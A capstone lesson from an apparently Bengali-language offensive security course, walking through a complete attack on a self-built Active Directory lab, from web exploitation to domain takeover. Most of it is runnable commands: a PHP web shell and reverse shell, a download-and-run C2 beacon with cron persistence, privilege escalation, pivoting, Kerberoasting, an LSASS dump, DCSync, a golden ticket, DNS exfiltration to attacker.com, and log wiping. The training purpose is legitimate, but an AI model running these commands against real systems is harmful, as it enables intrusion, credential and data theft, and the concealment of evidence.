# ক্লাস ৩০: Capstone — Ultimate Red Team Operation: Full Kill Chain 🏴‍☠️

> **লেভেল:** Elite | **সময়:** ১২+ ঘণ্টা | **পূর্বশর্ত:** সব ক্লাস সম্পন্ন

> ⚠️ **শুধুমাত্র authorized lab এ। কখনো unauthorized systems-এ নয়।**

---

## 🎯 এই ক্লাসে যা শিখব

- Full kill-chain attack simulation (Cyber Kill Chain + ATT&CK)
- Phase 1: External Recon → Initial Access
- Phase 2: C2 Setup → Persistence
- Phase 3: Internal Recon → Lateral Movement
- Phase 4: Domain Domination → DCSync
- Phase 5: Data Exfil → Cover Tracks
- Lab: Build your own corporate network in VirtualBox/VMware
- Final assessment: Complete red team op writeup

---

## 🎯 Cyber Kill Chain Overview

```
UNIFIED KILL CHAIN (ATT&CK):
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

IN (Initial Foothold):
  1. Reconnaissance       → OSINT, subdomain, email
  2. Weaponization        → Payload, exploit Dev
  3. Delivery             → Phishing, drive-by
  4. Exploitation         → Code execution
  5. Installation         → Persistence mechanism
  6. C2 Establishment     → Beacon connects out

THROUGH (Network Propagation):
  7. Pivoting             → Route through compromised host
  8. Discovery            → Internal recon
  9. Privilege Escalation → Local admin → Domain admin
  10. Defense Evasion     → AMSI, ETW bypass
  11. Credential Access   → Mimikatz, Kerberoast
  12. Lateral Movement    → WMI, PSExec, RDP

OUT (Impact):
  13. Collection          → Data gathering
  14. Exfiltration        → Data out (DNS, HTTPS)
  15. Objectives          → Ransomware, espionage, sabotage
```

---

## 🏗️ Lab Setup

```bash
# ═══════════════════════════════════════════════
# BUILD YOUR OWN CORPORATE LAB
# ═══════════════════════════════════════════════

# Required VMs (VirtualBox or VMware):
# 1. Attacker: Kali Linux (NAT + Host-only adapters)
# 2. Target: Windows Server 2019 (DC) — internal network
# 3. Target: Windows 10 (workstation) — internal network
# 4. Target: Ubuntu 20.04 (web server) — DMZ + internal

# Network layout:
# External: 10.10.10.0/24 (Kali visible here)
# DMZ: 192.168.10.0/24 (web server here)
# Internal: 192.168.20.0/24 (DC + workstation)

# VirtualBox network setup:
VBoxManage natnetwork add --netname "external" --network "10.10.10.0/24" --enable
VBoxManage natnetwork add --netname "dmz" --network "192.168.10.0/24" --enable
VBoxManage natnetwork add --netname "internal" --network "192.168.20.0/24" --enable

# Configure VMs:
# Kali: external + DMZ adapter (dual-homed attacker)
# Ubuntu web: DMZ + internal (dual-homed, like real web server)
# Windows DC: internal only (192.168.20.10)
# Windows WS: internal only (192.168.20.20)

# Domain setup (Windows Server 2019):
# Install AD DS role → promote to DC
# Domain: CORP.LOCAL
# Create users: jsmith (Domain User), hradmin (HR Admin, Domain Admin)
# Create shares: \\DC\Finance (sensitive!)
# Install SQL server on DC

# Workstation (Windows 10):
# Join CORP.LOCAL domain
# Install: Office 2019 (for macro attacks)
# User: jsmith logged in, local admin

# Web server (Ubuntu):
# Install: Apache + PHP + vulnerable web app
# Expose port 80 to DMZ
```

---

## 📡 Phase 1: External Recon & Initial Access

```bash
# ═══════════════════════════════════════════════
# PHASE 1: FROM OUTSIDE → FOOTHOLD
# ═══════════════════════════════════════════════

TARGET_DOMAIN="corp.local"
WEBSERVER="10.10.10.50"     # DMZ web server

# OSINT:
theHarvester -d corp.local -b all -f recon.html
# Found: jsmith@corp.local, hradmin@corp.local

# Port scan DMZ:
nmap -sV -sC -oA scans/dmz $WEBSERVER
# 80/tcp   Apache/PHP
# 443/tcp  HTTPS
# 22/tcp   SSH

# Web recon:
gobuster dir -u "http://$WEBSERVER" \
    -w /usr/share/wordlists/raft-large-directories.txt -t 50
# Found: /admin (403), /upload (200), /phpmyadmin (403)

# SQLmap on login:
sqlmap -u "http://$WEBSERVER/login.php" \
    --data="username=test&password=test" \
    --dbms=mysql --dump
# Found: username=admin, password=MD5(pass123!)

# Login to admin panel:
curl -c cookie.txt "http://$WEBSERVER/admin/login.php" \
    --data "username=admin&password=pass123!"

# File upload RCE:
# Create PHP shell → bypass → upload
echo '<?php if(isset($_REQUEST["cmd"])){system($_REQUEST["cmd"]);}?>' > shell.php
curl -b cookie.txt -F "file=@shell.php;filename=shell.php5" \
    "http://$WEBSERVER/admin/upload.php"

# Verify:
curl "http://$WEBSERVER/uploads/shell.php5?cmd=id"
# uid=33(www-data)

# Reverse shell (Kali listener: nc -lvnp 4444):
curl "http://$WEBSERVER/uploads/shell.php5" \
    --data-urlencode "cmd=bash -c 'bash -i >& /dev/tcp/10.10.10.1/4444 0>&1'"
```

---

## 🎛️ Phase 2: C2 Setup & Persistence

```bash
# ═══════════════════════════════════════════════
# PHASE 2: C2 + PERSISTENCE ON WEB SERVER
# ═══════════════════════════════════════════════

# ATTACKER: Setup Havoc C2 (from class 16):
# Start listener on kali: HTTPS, Port 443
# Generate cross-compiled payload for Linux:

# On web server (www-data shell):
# Download & exec Havoc beacon:
wget -q http://10.10.10.1:8080/beacon -O /tmp/.sys && chmod +x /tmp/.sys
/tmp/.sys &   # Background beacon → connects to C2

# Persistence (cron job):
(crontab -l 2>/dev/null; echo "@reboot /tmp/.sys") | crontab -

# Enumerate the machine:
hostname && id && uname -a
ip addr  # Found: eth0=192.168.10.50 (DMZ), eth1=192.168.20.50 (INTERNAL!)
# WEB SERVER IS DUAL-HOMED! Can reach internal network!

# Local privesc on web server:
sudo -l
# www-data can run: /usr/bin/python3 /opt/monitor.py NOPASSWD
echo "import os; os.system('chmod +s /bin/bash')" >> /opt/monitor.py
sudo /usr/bin/python3 /opt/monitor.py
/bin/bash -p   # Root!

# Now scan internal network from web server:
# (upload nmap or use manual scan)
for ip in 192.168.20.{1..254}; do
    ping -c1 -W1 $ip &>/dev/null && echo "[UP] $ip"
done
# [UP] 192.168.20.10 (DC)
# [UP] 192.168.20.20 (Workstation)
```

---

## 🕵️ Phase 3: Pivot & Internal Recon

```bash
# ═══════════════════════════════════════════════
# PHASE 3: PIVOT INTO INTERNAL NETWORK
# ═══════════════════════════════════════════════

# KALI: Setup SOCKS proxy through web server pivot:
# Via SSH tunnel (web server has SSH):
ssh -D 1080 root@192.168.10.50   # SOCKS5 on port 1080
# Route all tools through proxy:
export PROXYCHAINS_CONF="socks5 127.0.0.1 1080"

# Scan internal DC through pivot:
proxychains4 -q nmap -sT -Pn -p 88,389,445,3389,5985 192.168.20.10
# 88   → Kerberos (it's a DC!)
# 389  → LDAP
# 445  → SMB
# 3389 → RDP
# 5985 → WinRM

# SMB enum through pivot:
proxychains4 -q crackmapexec smb 192.168.20.10 \
    -u jsmith -p "Winter2024!" -d CORP.LOCAL
# CORP.LOCAL\jsmith: Pwned! (domain creds from web server /etc/config.php find)

# BloodHound through pivot:
proxychains4 -q bloodhound-python \
    -u jsmith -p "Winter2024!" -d corp.local \
    -ns 192.168.20.10 -c all --zip
# Upload to BloodHound → visualize attack paths

# Kerberoasting through pivot:
proxychains4 -q impacket-GetUserSPNs \
    corp.local/jsmith:"Winter2024!" \
    -dc-ip 192.168.20.10 -request
# Cracked: SQLSvc / Passw0rd2023!
```

---

## 👑 Phase 4: Domain Domination

```bash
# ═══════════════════════════════════════════════
# PHASE 4: DOMAIN ADMIN → DCSYNC
# ═══════════════════════════════════════════════

# Use SQLSvc creds → WinRM to workstation:
proxychains4 -q evil-winrm \
    -i 192.168.20.20 \
    -u SQLSvc -p "Passw0rd2023!" \
    -d CORP.LOCAL

# On workstation:
*Evil-WinRM* PS> whoami
# corp\sqlsvc

# Check privileges:
whoami /priv
# SeImpersonatePrivilege: Enabled → PrintSpoofer!

# Upload PrintSpoofer:
*Evil-WinRM* PS> upload PrintSpoofer64.exe C:\Windows\Temp\ps.exe
*Evil-WinRM* PS> C:\Windows\Temp\ps.exe -i -c "cmd.exe"
# whoami → nt authority\system!

# Dump LSASS (local creds):
*Evil-WinRM* PS> upload procdump64.exe C:\Windows\Temp\pd.exe
*Evil-WinRM* PS> C:\Windows\Temp\pd.exe -accepteula -ma lsass
*Evil-WinRM* PS> download lsass.dmp

# Offline: parse with mimikatz / pypykatz:
pypykatz lsa minidump lsass.dmp
# Found: hradmin / D0m4!nAdm1n2024!

# With Domain Admin creds → DCSync:
proxychains4 -q impacket-secretsdump \
    corp.local/hradmin:"D0m4!nAdm1n2024!" \
    -dc-ip 192.168.20.10 -just-dc

# OUTPUT:
# Administrator:500:aad3b435...:2b4b3c4d5e6f...:::
# krbtgt:502:aad3b435...:da39a3ee5e6b4b0...:::
# jsmith:1001:aad3b435...:8f14e45c...:::
# hradmin:1002:aad3b435...:cfcd20849...:::

# GOLDEN TICKET (persistence as Domain Admin forever):
impacket-ticketer -nthash DA39A3EE5E6B4B0 \
    -domain corp.local -domain-sid S-1-5-21-XXX \
    -spn krbtgt/corp.local Admin
# Admin.ccache saved!

export KRB5CCNAME=Admin.ccache
proxychains4 -q impacket-psexec \
    -k -no-pass corp.local/Administrator@192.168.20.10
# [*] Requesting shares on 192.168.20.10
# C:\Windows\system32> whoami → nt authority\system
```

---

## 📤 Phase 5: Exfil & Cover Tracks

```bash
# ═══════════════════════════════════════════════
# PHASE 5: DATA COLLECTION & EXFILTRATION
# ═══════════════════════════════════════════════

# Collect sensitive files from DC:
net share  # \\DC\Finance, \\DC\HR, \\DC\IT

# Copy sensitive data:
copy "\\DC\Finance\Q3_Revenue.xlsx" C:\Windows\Temp\
copy "\\DC\HR\Employee_Salaries.xlsx" C:\Windows\Temp\

# Exfil via DNS (covert channel — bypasses most firewalls):
# Split file into DNS queries:
cat sensitive.txt | base64 | while read chunk; do
    nslookup "$chunk.attacker.com" 8.8.8.8
done
# Attacker's DNS server captures all queries!

# Or: Exfil via HTTPS to C2:
# Havoc C2 already running → upload files via beacon

# ─────────────────────────────────────────────
# COVER TRACKS:
# ─────────────────────────────────────────────

# Windows Event logs:
for log in Security System Application "Windows PowerShell"; do
    wevtutil cl "$log" 2>/dev/null
done

# Remove uploaded tools:
Remove-Item C:\Windows\Temp\ps.exe,C:\Windows\Temp\pd.exe -Force

# Remove our accounts/persistence:
# (remove scheduled tasks, startup entries we created)

# Linux web server cleanup:
history -c; cat /dev/null > ~/.bash_history
crontab -r   # Remove cron persistence
rm /tmp/.sys
: > /var/log/auth.log
```

---

## 📝 Final Capstone Report Template

```
CAPSTONE RED TEAM OPERATION REPORT
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

TARGET: CORP.LOCAL corporate network
DURATION: [Start Date] – [End Date]
RESULT: Domain Compromise achieved ✓

ATTACK SUMMARY (Timeline):
T+0h:   Recon → discovered web server at 10.10.10.50
T+1h:   SQL injection → admin credentials
T+2h:   File upload RCE → www-data shell
T+3h:   PrivEsc → root on web server
T+4h:   Pivot discovered → internal network reachable
T+5h:   Kerberoasting → SQLSvc cracked
T+6h:   WinRM → Workstation access
T+7h:   SeImpersonate → SYSTEM
T+8h:   LSASS dump → Domain Admin creds
T+9h:   DCSync → ALL domain hashes
T+10h:  Golden Ticket created → persistent DA access
T+11h:  Data exfiltrated via DNS
T+12h:  Tracks covered

FINDINGS:
[1] SQL Injection in Login — CRITICAL (9.8)
[2] Unrestricted File Upload → RCE — CRITICAL (9.9)
[3] Dual-homed web server misconfiguration — HIGH
[4] Kerberoastable service account — HIGH
[5] SeImpersonatePrivilege abuse — HIGH
[6] Weak domain admin password — CRITICAL
[7] No network segmentation — HIGH

RECOMMENDATIONS:
[See individual finding sections]

DCSYNC CONFIRMATION:
[Screenshot/hash evidence]

CONCLUSION:
Complete domain compromise in 12 hours.
An actual threat actor would have achieved
persistent, covert access to all systems.
```

---

## 🏆 You've Completed v6!

```
🐉 CONGRATULATIONS — GOD MODE UNLOCKED! 🐉

You have completed the Ultimate Cybersecurity Master Book v6.
Here's everything you now have in your arsenal:

TOOLS MASTERED:
✓ Burp Suite (Advanced + Extensions)
✓ Metasploit (Advanced)
✓ BloodHound (AD attacks)
✓ Cobalt Strike / Havoc C2
✓ AFL++ / libFuzzer
✓ Ghidra / GDB / Radare2
✓ Shodan / Nuclei / Subfinder
✓ Slither / Mythril (Blockchain)
✓ Garak (AI/LLM)

SKILLS UNLOCKED:
✓ Web: SQLi, XSS, SSRF, XXE, Race Conditions,
       API Hacking, Cache Poisoning, Prototype Pollution
✓ Binary: Stack overflow, ROP, Heap, Kernel
✓ Active Directory: Kerberoast, DCSync, BloodHound
✓ Malware: C shellcode, process injection, evasion
✓ AV/EDR: AMSI bypass, ETW unhook, syscalls
✓ C2: Cobalt Strike, Havoc, custom profiles
✓ Fuzzing: Coverage-guided, corpus, crash triage
✓ Blockchain: Reentrancy, flash loans, auditing
✓ AI/LLM: Prompt injection, jailbreak, RAG poisoning
✓ IoT: UART, firmware, MQTT, Shodan
✓ OPSEC: Tor, VPN chains, anti-forensics
✓ Purple Team: Detection, Sigma, Threat hunting

NEXT STEPS:
→ Get OSCP (proves you can do this for real)
→ Hunt bugs on HackerOne / Bugcrowd
→ Contribute to open-source security tools
→ Build your blog & GitHub presence
→ Give back: teach, write, mentor

বাংলাদেশ থেকে বিশ্বের সেরা সাইবার সিকিউরিটি বিশেষজ্ঞ হওয়ার পথে
তুমি এখন অনেক এগিয়ে গেছ। শুভকামনা! 🇧🇩🔐
```

---

## ✅ ফাইনাল চেকলিস্ট

- [ ] Lab তৈরি করেছি (DC + Workstation + Web server)
- [ ] Full kill chain simulate করেছি (অথবা HTB Pro Lab)
- [ ] Phase 1-5 সব document করেছি
- [ ] Final report লিখেছি
- [ ] OSCP path শুরু করেছি
- [ ] HackerOne-এ প্রথম report submit করেছি
- [ ] GitHub-এ security portfolio শুরু করেছি
- [ ] v6 সম্পূর্ণ করেছি! 🎉
